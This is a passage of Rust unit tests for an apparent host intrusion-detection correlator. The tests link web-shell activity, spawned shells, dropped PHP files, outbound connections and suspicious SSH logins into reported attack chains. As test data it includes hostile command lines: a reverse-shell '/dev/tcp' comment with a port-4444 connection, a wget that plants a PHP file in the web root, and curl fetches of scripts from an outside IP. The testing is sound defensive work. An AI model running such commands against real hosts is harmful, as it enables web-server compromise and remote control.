        // a lineage that fits nobody: the foreign writer stays out
        let other: Vec<String> = ["vim", "bash"].iter().map(|s| s.to_string()).collect();
        assert!(c.file_ex(T0 + 600, "/var/www/html/v.php", 7002, "/usr/bin/vim", &other).is_empty());
    }

    #[test]
    fn a_connection_between_fork_and_exec_is_tied_to_its_parent() {
        let mut c = Correlator::default();
        shell_then_log(&mut c, T0, 50, 10, "POST", "/a.php");
        // pid 77 was forked by the shell (pid 50) and connects before it exec's (`bash -i >& /dev/tcp/...`): its own pid is unknown
        let g = c.conn(Conn { ts_ms: T0 + 400, pid: 77, ppid: 50, comm: "bash".into(), dst: "198.51.100.7".into(), port: 4444, udp: false });
        assert_eq!(g.len(), 1);
        let cn = edge(&g[0], "connects");
        assert_eq!((cn.len(), cn[0].conf), (1, 0.9), "tied by the parent: weaker than a pid the chain knows");
        valid(&g[0], "on");
        // a stranger's connection stays out
        assert!(c.conn(Conn { ts_ms: T0 + 500, pid: 78, ppid: 99, comm: "bash".into(), dst: "198.51.100.7".into(), port: 4444, udp: false }).is_empty());
    }

    #[test]
    fn one_web_worker_is_one_node_and_a_merged_chain_is_not_sent_alone() {
        let mut c = Correlator::default();
        c.file(T0, "/var/www/html/u/s.php", 4400, "/usr/sbin/php-fpm8.3");
        let up = c.web(web(T0 + 50, "POST", "/up.php", 200));
        let id = up[0].id.clone();
        for (i, t) in [(0u32, T0 + 1_000), (1, T0 + 3_000)] {
            c.exec(exec(t, 60 + i, 4400, "php-fpm8.3", "/bin/sh"));
            c.web(web(t + 100, "GET", "/u/s.php", 200));
        }
        assert_eq!(c.chains.len(), 1, "both commands joined the upload chain");
        let ch = c.chains.values().next().unwrap();
        assert_eq!(ch.id, id);
        assert_eq!(ch.nodes.iter().filter(|n| n.props.get("role") == Some(&json!("web_worker"))).count(), 1, "the worker that served both commands is one node");
        assert_eq!(c.retired.len(), 2);
        let mut s = Sender::default();
        let mut other = ch.clone();
        other.id = "gone-1".into();
        s.offer(&other, T0);
        s.forget("gone-1");
        assert!(s.take(T0 + 60_000, "on").is_empty());
    }

    #[test]
    fn a_file_with_unknown_writer_is_attached_only_when_the_chain_names_it_and_never_makes_it_critical() {
        // M7: before, ANY file that appeared in a web folder within a minute of a chain was hung on it (kind `file`, +3), which made
        // an ordinary shell-below-the-web-server chain critical by coincidence
        let mut c = Correlator::default();
        let ch = shell_then_log(&mut c, T0, 50, 10, "POST", "/a.php");
        assert!(!is_critical(&ch));
        // a file that nothing in the chain names: not attached (it may wait for an upload request of its own, that is another chain)
        let f = c.file(T0 + 500, "/var/www/html/cache-x/random.php", 0, "");
        assert!(f.iter().all(|x| x.id != ch.id), "random file hung on the chain");
        let again = c.exec(exec(T0 + 600, 51, 50, "sh", "/usr/bin/id"));
        assert!(again.iter().all(|x| !is_critical(x)));
        // the program's command line names the file: attached, but weak and never critical
        let mut d = Correlator::default();
        d.web(web(T0 + 150, "POST", "/a.php", 200));
        let mut p = exec(T0, 50, 10, "php-fpm", "/bin/sh");
        p.args = "sh -c wget -O /var/www/html/y.php http://x/y".into();
        d.exec(p);
        let f = d.file(T0 + 500, "/var/www/html/y.php", 0, "");
        assert_eq!(f.len(), 1);
        assert_eq!(edge(&f[0], "follows").len(), 1);
        assert!(edge(&f[0], "follows")[0].conf < 0.5);
        assert!(f[0].gap_list.iter().any(|g| g.reason == "no_writer_pid"));
        assert!(!f[0].kinds.contains(&"file") && !is_critical(&f[0]), "an unknown writer must not make the chain critical: {:?}", f[0].kinds);
        valid(&f[0], "on");
        // a request of the chain names the file: attached the same weak way
        let mut e = Correlator::default();
        shell_then_log(&mut e, T0, 50, 10, "GET", "/y.php");
        let f = e.file(T0 + 500, "/var/www/html/y.php", 0, "");
        assert_eq!(f.len(), 1);
        assert!(!is_critical(&f[0]));
        // too long after the program: not by its command line any more
        let mut g = Correlator::default();
        g.web(web(T0 + 150, "POST", "/a.php", 200));
        let mut p = exec(T0, 50, 10, "php-fpm", "/bin/sh");
        p.args = "sh -c touch y.php".into();
        g.exec(p);
        assert!(g.file(T0 + 40_000, "/var/www/html/y.php", 0, "").iter().all(|x| x.nodes.iter().all(|n| n.kind != "file")));
    }

    #[test]
    fn a_port_scan_or_a_file_flood_from_a_web_shell_stays_cheap_and_bounded() {
        // M2: links grew without bound, the dedupe was linear and every connection copied the whole chain: quadratic in the sensor thread
        let mut c = Correlator::default();
        shell_then_log(&mut c, T0, 50, 10, "POST", "/a.php");
        let t = std::time::Instant::now();
        let mut copies = 0usize;
        for i in 0..50_000u32 {
            let r = c.conn(conn(T0 + 1_000 + (i / 100) as i64, 50, "198.51.100.7", (1 + i % 60_000) as u16));
            copies += r.len();
        }
        let el = t.elapsed();
        println!("PORTSCAN 50000 distinct connections: {el:?}, chain copies {copies}");
        assert!(el.as_secs() < 5, "50 000 connections took {el:?}");
        assert!(copies <= 24 + 64 + 40, "the chain was copied {copies} times");
        let ch = c.chains.values().next().unwrap();
        assert!(ch.links.len() <= MAX_LINKS, "{}", ch.links.len());
        assert!(ch.net_seen.len() <= MAX_NET);
        assert!(ch.dropped > 0 && ch.nodes.len() < chainwire::MAX_NODES);
        // the score does not run away and the document is still valid and small
        assert!(ch.score < 100);
        let doc = valid(ch, "on");
        assert!(doc["nodes"].as_array().unwrap().iter().any(|n| n["kind"] == "more"));
        // many new files from known writers: the same bounds (the writer is a program of the chain)
        let mut f = Correlator::default();
        shell_then_log(&mut f, T0, 50, 10, "POST", "/a.php");
        let t = std::time::Instant::now();
        let mut copies = 0usize;
        for i in 0..4_000u32 {
            copies += f.file(T0 + 1_000 + i as i64, &format!("/var/www/html/up/f{i}.php"), 50, "/bin/sh").len();
        }
        assert!(t.elapsed().as_secs() < 20, "{:?}", t.elapsed());
        assert!(copies <= 24 + 40, "{copies}");
        assert!(f.chains.values().next().unwrap().links.len() <= MAX_LINKS);
        // global entry point, as the sensor thread calls it
        let _g = GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_kill(false);
        set_enabled(true);
        let now = now_ms();
        note_web(now, now, "203.0.113.9", "POST", "/a.php", 200, 10);
        note_exec(Proc { ts_ms: now + 100, pid: 5000, ppid: 4000, comm: "sh".into(), pcomm: "php-fpm".into(), file: "/bin/sh".into(), args: "-c x".into(), uid: Some(33), ..Default::default() });
        drain();
        let t = std::time::Instant::now();
        for i in 0..30_000u32 {
            note_conn(Conn { ts_ms: now + 200, pid: 5000, ppid: 4000, comm: "sh".into(), dst: "198.51.100.7".into(), port: (1 + i % 60_000) as u16, udp: false });
        }
        assert!(t.elapsed().as_secs() < 5, "{:?}", t.elapsed());
        assert!(drain().len() <= 200);
        set_enabled(false);
        drain();
    }

    #[test]
    fn the_off_switch_also_stops_the_correlation_in_memory() {
        // M4: TYROSD_CHAIN=0 only closed `chain.conf`; with the eBPF sensors (`set_enabled(true)`) the correlation ran on
        let _g = GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_kill(true);
        set_enabled(true);
        set_minimal(true);
        set_send(true);
        assert!(!enabled() && !send_enabled() && !minimal());
        assert!(note_web(1, 1, "1.1.1.1", "GET", "/", 200, 1).is_empty());
        assert!(note_exec(exec(1, 1, 1, "php-fpm", "/bin/sh")).is_empty());
        assert!(!interested(1, "php-fpm"));
        assert!(CORR.lock().unwrap().is_none(), "nothing is kept in memory");
        set_kill(false);
        set_enabled(true);
        assert!(enabled());
        set_enabled(false);
        drain();
    }

    #[test]
    fn the_sender_has_a_hard_hourly_ceiling_even_for_critical_chains() {
        // M1: critical chains were exempt from the brake: a web shell could make the host report without bound
        fn crit(i: u32) -> Chain {
            let mut c = Chain { id: format!("k{i}-1"), confidence: 1.0, score: 9, ..Default::default() };
            c.kinds = vec!["web", "exec", "net"];
            c.node(Spec::new("request", T0 + i as i64, "log", "weblog", json!({"method": "POST", "path": "/a.php", "status": 200})).at("TA0001", "T1190").outcome("succeeded", "http_status"));
            c
        }
        let mut s = Sender::default();
        // MAX_PENDING bounds the queue; offer and take in rounds like the sender thread does
        let mut got = Vec::new();
        let mut now = T0 + QUIET_MS;
        for round in 0..6u32 {
            for i in 0..190 {
                s.offer(&crit(round * 190 + i), now - QUIET_MS);
            }
            got.extend(s.take(now, "on"));
            now += 1_000;
        }
        let fresh = got.iter().filter(|r| r.fresh).count() as u32;
        assert_eq!(fresh, MAX_NEW_HARD_PER_HOUR, "critical chains stop at the hard ceiling");
        assert!(s.dropped > 0);
        // a chain that was already reported still gets its update
        s.offer(&crit(3), now + UPDATE_MS);
        assert!(s.take(now + UPDATE_MS + QUIET_MS, "on").iter().any(|r| r.id == "k3-1" && !r.fresh));
        // the report names the chain: the central server bundles equal alerts (rule + detail) for an hour (M5)
        assert!(got[0].detail.contains(&format!("chain={}", got[0].id)), "{}", got[0].detail);
        assert_ne!(got[0].detail, got[1].detail, "two chains must not share one alert detail");
    }

    #[test]
    fn request_times_come_from_the_log_and_the_fallback_says_so() {
        // M6
        let read = T0 + 60_000;
        // a busy server: the line is read 20 s after the request ended; the log time is the truth (middle of its second)
        assert_eq!(web_time(read, T0 + 40_000), (T0 + 40_500, true));
        // never later than the read time
        assert_eq!(web_time(T0 + 40_200, T0 + 40_000), (T0 + 40_200, true));
        // not readable, in the future, or from before anything could be joined: the read time, marked
        assert_eq!(web_time(read, 0), (read, false));
        assert_eq!(web_time(read, read + 10_000), (read, false));
        assert_eq!(web_time(read, read - 10 * 60_000), (read, false));
        // a request without log time is `inferred` and carries the hole `log_delay`
        let mut c = Correlator::default();
        let mut w = web(T0 + 150, "POST", "/up/s.php", 200);
        w.log_time = false;
        c.file(T0 + 100, "/var/www/html/up/s.php", 4400, "/usr/sbin/php-fpm8.2");
        let out = c.web(w);
        assert_eq!(out.len(), 1);
        let r = out[0].nodes.iter().find(|n| n.kind == "request").unwrap();
        assert_eq!(r.t_prec, "inferred");
        assert!(out[0].gap_list.iter().any(|g| g.reason == "log_delay" && g.between.first() == Some(&r.id)));
        valid(&out[0], "off");
        // with a log time: `log` and no such hole
        let mut d = Correlator::default();
        d.file(T0 + 100, "/var/www/html/up/s.php", 4400, "/usr/sbin/php-fpm8.2");
        let out = d.web(web(T0 + 150, "POST", "/up/s.php", 200));
        assert_eq!(out[0].nodes.iter().find(|n| n.kind == "request").unwrap().t_prec, "log");
        assert!(!out[0].gap_list.iter().any(|g| g.reason == "log_delay"));
        // a request that waited a minute in the read queue does not join a program that started much later
        let mut e = Correlator::default();
        let (ts, lt) = web_time(T0 + 60_000, T0 + 10_000); // logged at +10 s, read at +60 s
        e.web(Web { ts_ms: ts, ip: "203.0.113.7".into(), method: "POST".into(), path: "/a.php".into(), status: 200, size: 1, log_time: lt });
        let ch = e.exec(exec(T0 + 60_000, 50, 10, "php-fpm", "/bin/sh"));
        assert!(ch[0].nodes.iter().all(|n| n.kind != "request"), "a request from 50 s earlier was blamed");
    }

    #[test]
    fn measures_attach_by_address_or_file_and_never_invent_an_outcome() {
        let mut c = Correlator::default();
        shell_then_log(&mut c, T0, 50, 10, "POST", "/a.php");
        c.file(T0 + 300, "/var/www/html/y.php", 50, "/bin/sh");
        let a = c.action(T0 + 6_000, "block_ip", "203.0.113.7", "", true, "both");
        assert_eq!(a.len(), 1);
        let act = node(&a[0], "action");
        assert_eq!(act.len(), 1);
        assert_eq!((act[0].outcome, act[0].outcome_by), ("succeeded", "action_result"));
        assert_eq!(act[0].props["affects"], "both");
        assert_eq!(act[0].phase, "TA0001", "the action carries the tactic of the step it answers");
        assert_eq!(edge(&a[0], "blocks").len(), 1);
        // the request itself keeps its own outcome: a later block does not change what happened before
        assert_eq!(node(&a[0], "request")[0].outcome, "succeeded");
        // failed measure: outcome unknown
        let f = c.action(T0 + 7_000, "quarantine", "", "/var/www/html/y.php", false, "existing");
        let act = node(&f[0], "action").into_iter().find(|n| n.props["action"] == "quarantine").unwrap();
        assert_eq!((act.outcome, act.outcome_by), ("unknown", ""));
        // another address / file: nothing
        assert!(c.action(T0 + 8_000, "block_ip", "198.51.100.99", "", true, "both").is_empty());
        valid(&f[0], "on");
    }

    #[test]
    fn command_lines_are_scrubbed_and_paths_lose_their_query() {
        let mut c = Correlator::default();
        c.web(web(T0 + 50, "POST", "/a.php?token=SECRETQUERY&x=1", 200));
        let mut p = exec(T0 + 100, 50, 10, "php-fpm", "/bin/sh");
        p.args = "-c curl -u admin:SuperSecret99 http://198.51.100.7/x".into();
        let ch = c.exec(p);
        let doc = serde_json::to_string(&ch[0].wire_raw("on")).unwrap();
        assert!(!doc.contains("SuperSecret99") && !doc.contains("SECRETQUERY"), "{doc}");
        let t = ch[0].wire_json("on").unwrap();
        assert!(!t.contains("SuperSecret99") && !t.contains("SECRETQUERY"));
    }

    #[test]
    fn many_programs_are_summarized_and_the_document_stays_small() {
        let mut c = Correlator::default();
        shell_then_log(&mut c, T0, 50, 10, "POST", "/a.php");
        let mut last = Chain::default();
        for i in 0..60u32 {
            let mut p = exec(T0 + 200 + i as i64, 100 + i, 50, "sh", "/usr/bin/id");
            p.args = "x".repeat(300);
            p.file = format!("/usr/bin/{}", "y".repeat(250));
            for ch in c.exec(p) {
                last = ch;
            }
        }
        assert!(last.nodes.len() < chainwire::MAX_NODES, "{}", last.nodes.len());
        assert!(last.dropped > 30, "{}", last.dropped);
        let v = valid(&last, "on");
        assert_eq!(v["nodes"].as_array().unwrap().last().unwrap()["kind"], "more");
        assert_eq!(v["truncated"], last.dropped);
        assert!(v["gaps"].as_array().unwrap().iter().any(|g| g["reason"] == "truncated"));
        // an absurd set of long values falls back to shorter text, never to a broken or oversize document
        let t = last.wire_json("on").unwrap();
        assert!(t.len() <= chainwire::MAX_WIRE);
    }

    #[test]
    fn very_long_values_still_fit_and_the_last_resort_keeps_ten_nodes() {
        let mut c = Chain { id: "x-1".into(), confidence: 1.0, ..Default::default() };
        for i in 0..23 {
            c.node(Spec::new("process", T0 + i, "exact", "ebpf_exec", json!({"pid": i, "comm": "c".repeat(60), "exe": "e".repeat(299), "argv": "a".repeat(299)})).outcome("succeeded", "kernel_exec"));
        }
        let t = c.wire_json("on").unwrap();
        assert!(t.len() <= chainwire::MAX_WIRE, "{}", t.len());
        let v: Value = serde_json::from_str(&t).unwrap();
        testkit::validate(&v).unwrap();
        let mut raw = c.wire_raw("on");
        keep_first_nodes(&mut raw, 10);
        let n = chainwire::normalize(&raw).unwrap();
        testkit::validate(&n).unwrap();
        assert_eq!(n["nodes"].as_array().unwrap().len(), 11);
        assert_eq!(n["nodes"][10]["kind"], "more");
        assert_eq!(n["nodes"][10]["props"]["n"], 13);
    }

    #[test]
    fn a_second_exec_of_the_same_pid_updates_the_node_instead_of_opening_a_chain() {
        let mut c = Correlator::default();
        c.web(web(T0 + 50, "POST", "/a.php", 200));
        let first = c.exec(exec(T0 + 100, 50, 10, "php-fpm", "/bin/sh"));
        assert_eq!(first.len(), 1);
        let mut second = exec(T0 + 130, 50, 10, "php-fpm", "/usr/bin/bash");
        second.args = "-c reverse".into();
        let again = c.exec(second);
        assert_eq!(again.len(), 1);
        assert_eq!(again[0].id, first[0].id, "same chain");
        assert_eq!(c.chains.len(), 1);
        let sh = node(&again[0], "process").into_iter().find(|n| n.props.get("pid") == Some(&json!(50))).unwrap();
        assert_eq!(sh.props["exe"], "/usr/bin/bash");
        assert_eq!(sh.props["argv"], "-c reverse");
        assert_eq!(again[0].nodes.len(), first[0].nodes.len(), "no new node");
        // a child of that process still finds its parent
        let kids = c.exec(exec(T0 + 200, 51, 50, "bash", "/usr/bin/curl"));
        assert_eq!(edge(&kids[0], "spawns").len(), 2);
    }

    #[test]
    fn container_ids_reach_the_nodes() {
        let mut c = Correlator::default();
        c.web(web(T0 + 50, "POST", "/a.php", 200));
        let mut p = exec(T0 + 100, 50, 10, "php-fpm", "/bin/sh");
        p.container = "0123456789ab".into();
        let ch = c.exec(p);
        assert!(ch[0].nodes.iter().filter(|n| n.kind == "process").all(|n| n.props["container"] == "0123456789ab"));
    }

    fn sender_chain(i: u32, critical: bool) -> Chain {
        let mut c = Chain { id: format!("f{i}-1"), confidence: 1.0, score: 9, ..Default::default() };
        c.kinds = if critical { vec!["web", "exec", "net"] } else { vec!["web", "file"] };
        c.node(Spec::new("request", T0 + i as i64, "log", "weblog", json!({"method": "POST", "path": "/a.php", "status": 200})).at("TA0001", "T1190").outcome("succeeded", "http_status"));
        c
    }

    /// Review 2026-12-19 M2: an escalation to critical is not held back by the update interval; a flush at the end sends what still waits
    #[test]
    fn escalation_is_not_braked_and_the_final_flush_sends_the_rest() {
        let mut s = Sender::default();
        let t = T0;
        s.offer(&sender_chain(1, false), t);
        assert_eq!(s.take(t + QUIET_MS, "on").len(), 1);
        // the same chain grows and becomes critical 5 s later: out at once, not after UPDATE_MS
        s.offer(&sender_chain(1, true), t + QUIET_MS + 5_000);
        let r = s.take(t + QUIET_MS + 5_000 + QUIET_MS, "on");
        assert_eq!(r.len(), 1);
        assert!(!r[0].fresh && r[0].severity == "critical");
        // a further plain update of a critical chain waits for the interval
        s.offer(&sender_chain(1, true), t + QUIET_MS + 12_000);
        assert!(s.take(t + QUIET_MS + 12_000 + QUIET_MS, "on").is_empty());
        // a fresh chain inside its quiet time and an update inside the interval: the flush at the end takes both (far in the future)
        s.offer(&sender_chain(2, false), t + 20_000);
        let r = s.take(t + 20_000 + 10_000_000 + MAX_WAIT_MS + UPDATE_MS + 1_000, "on");
        let ids: Vec<&str> = r.iter().map(|x| x.id.as_str()).collect();
        assert!(ids.contains(&"f2-1") && ids.contains(&"f1-1"), "{ids:?}");
    }

    #[test]
    fn sender_brakes_floods_but_never_the_critical_chain() {
        fn chain(i: u32, critical: bool) -> Chain {
            let mut c = Chain { id: format!("c{i}-1"), confidence: 1.0, score: 9, ..Default::default() };
            c.kinds = if critical { vec!["web", "exec", "net"] } else { vec!["web", "file"] };
            c.node(Spec::new("request", T0 + i as i64, "log", "weblog", json!({"method": "POST", "path": "/a.php", "status": 200})).at("TA0001", "T1190").outcome("succeeded", "http_status"));
            c
        }
        let mut s = Sender::default();
        let t = T0;
        // not due before the quiet time (a chain is still completed in its first seconds: late request lines, merges)
        s.offer(&chain(1, false), t);
        assert!(s.take(t + QUIET_MS - 1_000, "on").is_empty());
        let r = s.take(t + QUIET_MS, "on");
        assert_eq!(r.len(), 1);
        assert!(r[0].fresh && r[0].json.contains("tyrosec.chain/1") && r[0].severity == "high");
        // growth: not again before UPDATE_MS (60 s), then as an update
        s.offer(&chain(1, false), t + QUIET_MS + 500);
        assert!(s.take(t + QUIET_MS + 3_000, "on").is_empty());
        assert!(s.take(t + QUIET_MS + 12_000, "on").is_empty(), "no update within 60 s of the report");
        let r = s.take(t + QUIET_MS + UPDATE_MS + 1_000, "on");
        assert_eq!(r.len(), 1);
        assert!(!r[0].fresh);
        // a chain that keeps growing is still sent after MAX_WAIT_MS
        let mut busy = chain(2, true);
        let mut now = t + 20_000;
        s.offer(&busy, now);
        let mut got = 0;
        for _ in 0..30 {
            now += 1_000;
            busy.score += 1;
            s.offer(&busy, now); // changes every second: never quiet
            got += s.take(now, "on").len();
        }
        assert!(got >= 1, "a busy chain must not wait forever");
        // 40 new non-critical chains within the hour: 30 pass in total, the rest is counted
        let new_before = s.hour_new;
        let dropped0 = s.dropped;
        for i in 10..50 {
            s.offer(&chain(i, false), now);
        }
        let r = s.take(now + QUIET_MS, "on");
        let sent_new = r.iter().filter(|x| x.id != "c2-1").count() as u32; // the busy chain may come along as an update
        assert_eq!(sent_new + new_before, MAX_NEW_PER_HOUR, "the hourly allowance is used up exactly");
        assert_eq!(s.dropped - dropped0, 40 - sent_new as u64);
        // a critical chain still passes
        s.offer(&chain(99, true), now + 10_000);
        let r = s.take(now + 10_000 + QUIET_MS, "on");
        assert_eq!(r.len(), 1);
        assert_eq!(r[0].severity, "critical");
        // not an incident (one kind): never sent
        let mut weak = chain(100, false);
        weak.kinds = vec!["web"];
        s.offer(&weak, now + 20_000);
        assert!(s.take(now + 60_000, "on").iter().all(|r| r.id != weak.id), "an incomplete chain is never sent");
        // the hour passes: new chains are accepted again
        s.offer(&chain(200, false), t + 3_700_000);
        assert_eq!(s.take(t + 3_700_000 + QUIET_MS, "on").len(), 1);
    }

    #[test]
    fn sending_is_off_by_default_and_globals_feed_the_sender() {
        let _g = GLOBAL.lock().unwrap_or_else(|e| e.into_inner());
        set_send(false);
        assert!(!send_enabled());
        assert!(take_reports(now_ms() + 1_000_000).is_empty());
        apply_conf("minimal send");
        assert!(minimal() && send_enabled());
        apply_conf("");
        assert!(!minimal() && !send_enabled());
        apply_conf("send bogus");
        assert!(!minimal() && send_enabled());
        set_minimal(true);
        set_send(true);
        let now = now_ms();
        note_file(now, "/var/www/html/up/zz_global.php", 0, "");
        note_web(now + 40, now + 40, "203.0.113.7", "POST", "/up/zz_global.php", 200, 5);
        let r = take_reports(now + 10_000);
        assert!(r.iter().any(|x| x.json.contains("zz_global.php")), "{}", r.len());
        let doc: Value = serde_json::from_str(&r[0].json).unwrap();
        testkit::validate(&doc).unwrap();
        assert_eq!(doc["sensor"], "off");
        set_send(false);
        set_minimal(false);
        drain();
    }

    #[test]
    fn schema_and_example_are_in_sync_with_the_generated_documents() {
        let mut c = Correlator::default();
        c.file(T0 + 100, "/var/www/html/uploads/s.php", 4400, "/usr/sbin/php-fpm8.2");
        c.web(web(T0 + 150, "POST", "/uploads/up.php", 200));
        c.exec(exec(T0 + 2_050, 5001, 4400, "php-fpm", "/bin/sh"));
        c.web(web(T0 + 2_200, "GET", "/uploads/s.php", 200));
        c.exec(exec(T0 + 2_300, 5002, 5001, "sh", "/usr/bin/curl"));
        let g = c.conn(conn(T0 + 2_500, 5002, "198.51.100.7", 443));
        let a = c.action(T0 + 6_000, "block_ip", "203.0.113.7", "", true, "both");
        valid(&g[0], "on");
        let v = valid(&a[0], "on");
        // every key the agent produces is documented in the schema's props
        let schema: Value = serde_json::from_str(testkit::SCHEMA_TEXT).unwrap();
        for n in v["nodes"].as_array().unwrap() {
            for k in n["props"].as_object().unwrap().keys() {
                assert!(schema["$defs"]["props"]["properties"].get(k).is_some(), "undocumented prop {k}");
            }
        }
    }
}

impl Chain {
    #[cfg(test)]
    fn edge_trigger(&self) -> &CEdge {
        self.edges.iter().find(|e| e.kind == "triggers").expect("triggers edge")
    }
}

/// Failed SSH attempts per source over the last 24 hours: a session chain is opened only for a login after at least
/// `SESSION_MIN_FAILS` of them (the same threshold the central server's map uses for "login after attempts"), so that the
/// commands of an ordinary administrator never leave the host.
#[derive(Default)]
pub struct LoginGate {
    /// ip -> (failed attempts, time of the first one in seconds)
    fails: HashMap<String, (u32, i64)>,
}

pub const SESSION_MIN_FAILS: u32 = 10;

/// What the auth thread of the agent does with a login event (the logic lives here to be tested): nothing while the chain correlation is
/// off; failed attempts count only from the confirmed source (`ssh`, the journal; lines of `auth.log` are `ssh_unverified` and can be forged);
/// a confirmed success after enough failures from the same address opens the session chain. Returns whether a chain was opened.
#[allow(clippy::too_many_arguments)]
pub fn on_login_event(gate: &mut LoginGate, success: bool, service: &str, ip: &str, count: u32, session_pid: u32, user: &str, method: &str, now_ms: i64) -> bool {
    if !enabled() {
        return false;
    }
    let now_s = now_ms / 1000;
    if !success {
        if service == "ssh" {
            gate.fail(ip, count, now_s);
        }
        return false;
    }
    service == "ssh" && session_pid > 1 && gate.opens_session(ip, now_s) && !note_login(now_ms, session_pid, user, ip, method).is_empty()
}
const GATE_MAX_IPS: usize = 512;
const GATE_WINDOW_S: i64 = 86_400;

impl LoginGate {
    pub fn fail(&mut self, ip: &str, count: u32, now_s: i64) {
        if ip.is_empty() {
            return;
        }
        if !self.fails.contains_key(ip) && self.fails.len() >= GATE_MAX_IPS {
            if let Some(old) = self.fails.iter().min_by_key(|(_, v)| v.1).map(|(k, _)| k.clone()) {
                self.fails.remove(&old);
            }
        }
        let e = self.fails.entry(ip.to_string()).or_insert((0, now_s));
        if now_s - e.1 > GATE_WINDOW_S {
            *e = (0, now_s);
        }
        e.0 = e.0.saturating_add(count.max(1));
    }

    /// does a successful login from `ip` open a session chain?
    pub fn opens_session(&self, ip: &str, now_s: i64) -> bool {
        self.fails.get(ip).is_some_and(|(n, t0)| now_s - *t0 <= GATE_WINDOW_S && *n >= SESSION_MIN_FAILS)
    }
}

#[cfg(test)]
mod session_tests {
    use super::*;
    use crate::chainwire::testkit;

    const T: i64 = 1_766_138_400_000;

    fn pr(t: i64, pid: u32, ppid: u32, pcomm: &str, file: &str, args: &str) -> Proc {
        Proc { ts_ms: t, pid, ppid, comm: base_of(file).into(), pcomm: pcomm.into(), file: file.into(), args: args.into(), cgroup: 1, uid: Some(1000), ..Default::default() }
    }

    fn valid(c: &Chain) -> Value {
        let t = c.wire_json("on").expect("wire_json");
        let v: Value = serde_json::from_str(&t).unwrap();
        testkit::validate(&v).unwrap();
        chainwire::parse(&t).unwrap();
        v
    }

    /// sshd (session process 100) -> sshd user process 101 -> bash 102 -> `ls`, sudo 104 -> curl 105 -> connection
    fn session() -> (Correlator, Chain) {
        let mut c = Correlator::default();
        let l = c.login(T, 100, "alice", "203.0.113.9", "password");
        assert_eq!(l.len(), 1);
        assert!(!is_incident(&l[0]), "a login alone is no incident");
        // the user process of sshd is not a tool: not a node, but known as a parent
        assert!(c.exec(pr(T + 500, 101, 100, "sshd", "/usr/sbin/sshd", "")).is_empty());
        let sh = c.exec(pr(T + 900, 102, 101, "sshd", "/usr/bin/bash", ""));
        assert_eq!(sh.len(), 1, "the login shell is the anchor");
        assert!(c.exec(pr(T + 2_000, 103, 102, "bash", "/usr/bin/ls", "-la")).is_empty(), "ls is not a step of the story");
        let su = c.exec(pr(T + 3_000, 104, 102, "bash", "/usr/bin/sudo", "-n id"));
        assert_eq!(su.len(), 1);
        let cu = c.exec(pr(T + 4_000, 105, 104, "sudo", "/usr/bin/curl", "http://198.51.100.7/x.sh"));
        assert_eq!(cu.len(), 1, "a child of a recorded program is recorded");
        let cn = c.conn(Conn { ts_ms: T + 4_200, pid: 105, ppid: 104, comm: "curl".into(), dst: "198.51.100.7".into(), port: 80, udp: false });
        (c, cn.into_iter().last().expect("connection joins the session chain"))
    }

    #[test]
    fn a_session_chain_runs_from_the_login_to_the_connection() {
        let (_, ch) = session();
        assert!(ch.kinds.contains(&"login") && ch.kinds.contains(&"exec") && ch.kinds.contains(&"net"));
        let nodes: Vec<&str> = ch.nodes.iter().map(|n| n.kind).collect();
        assert_eq!(nodes, ["login", "process", "process", "process", "connection"]);
        assert_eq!(ch.nodes[0].props.get("session_pid").and_then(|v| v.as_u64()), Some(100));
        assert_eq!(ch.nodes[0].props.get("method").and_then(|v| v.as_str()), Some("password"));
        // login -> shell (authenticates) -> sudo (spawns) -> curl (spawns) -> connection
        assert_eq!(ch.edges.iter().filter(|e| e.kind == "authenticates").count(), 1);
        assert_eq!(ch.edges.iter().filter(|e| e.kind == "spawns").count(), 2);
        assert_eq!(ch.edges.iter().filter(|e| e.kind == "connects").count(), 1);
        assert!(is_incident(&ch));
        assert!(!is_critical(&ch), "the session chain never raises the critical level on its own");
        let v = valid(&ch);
        assert_eq!(v["nodes"][0]["kind"], "login");
    }

    /// the log line of the login comes late: a session that already ran its programs is joined afterwards (lab proof: 0.45 s)
    #[test]
    fn a_login_noticed_late_claims_the_programs_it_started_before() {
        let mut c = Correlator::default();
        // the correlator did not know the session: the programs were not recorded. The parents (sshd user process 101 below 100) are in
        // its table because the sensor told it about them.
        c.procs.insert(101, Node { p: pr(T + 500, 101, 100, "sshd", "/usr/sbin/sshd", ""), root: None });
        let back = vec![
            Recent::Exec { ts: T + 900, pid: 102, ppid: 101, uid: 1000, comm: "bash".into(), pcomm: "sshd".into(), file: "/usr/bin/bash".into(), args: "-c id; sudo -n id".into(), cgroup: 1 },
            Recent::Exec { ts: T + 1_000, pid: 103, ppid: 102, uid: 1000, comm: "id".into(), pcomm: "bash".into(), file: "/usr/bin/id".into(), args: "".into(), cgroup: 1 },
            Recent::Exec { ts: T + 1_100, pid: 104, ppid: 102, uid: 0, comm: "curl".into(), pcomm: "bash".into(), file: "/usr/bin/curl".into(), args: "http://198.51.100.7/x".into(), cgroup: 1 },
            // not below the session
            Recent::Exec { ts: T + 1_100, pid: 900, ppid: 899, uid: 0, comm: "curl".into(), pcomm: "cron".into(), file: "/usr/bin/curl".into(), args: "x".into(), cgroup: 1 },
            Recent::Conn(Conn { ts_ms: T + 1_200, pid: 104, ppid: 102, comm: "curl".into(), dst: "198.51.100.7".into(), port: 80, udp: false }),
        ];
        let l = c.login(T + 1_400, 100, "alice", "203.0.113.9", "password");
        assert_eq!(l.len(), 1);
        let got = c.replay(back);
        let ch = got.last().expect("the chain grew");
        let kinds: Vec<&str> = ch.nodes.iter().map(|n| n.kind).collect();
        assert_eq!(kinds, ["login", "process", "process", "process", "connection"], "{kinds:?}");
        assert!(is_incident(ch), "score {}", ch.score);
        assert!(!ch.nodes.iter().any(|n| n.props.get("pid").and_then(|v| v.as_u64()) == Some(900)));
        valid(ch);
    }

    /// process numbers of the log and of the sensor need not agree (agent in a container, WSL): the first program is found by its user,
    /// the rest by their parents
    #[test]
    fn the_first_program_is_found_by_user_and_time_when_the_pids_do_not_match() {
        let mut c = Correlator::default();
        c.login(T, 100, "alice", "203.0.113.9", "password");
        c.sessions.get_mut(&100).unwrap().uid = Some(1000);
        let mut sh = pr(T + 400, 7_002, 7_001, "sshd", "/usr/bin/bash", "-c id; curl http://198.51.100.7/x");
        assert!(interested_uid_in(&mut c, &sh));
        // another user, the root monitor of sshd, a login long ago: no
        sh.uid = Some(0);
        assert!(!interested_uid_in(&mut c, &sh));
        sh.uid = Some(1000);
        sh.ts_ms = T + 120_000;
        assert!(!interested_uid_in(&mut c, &sh));
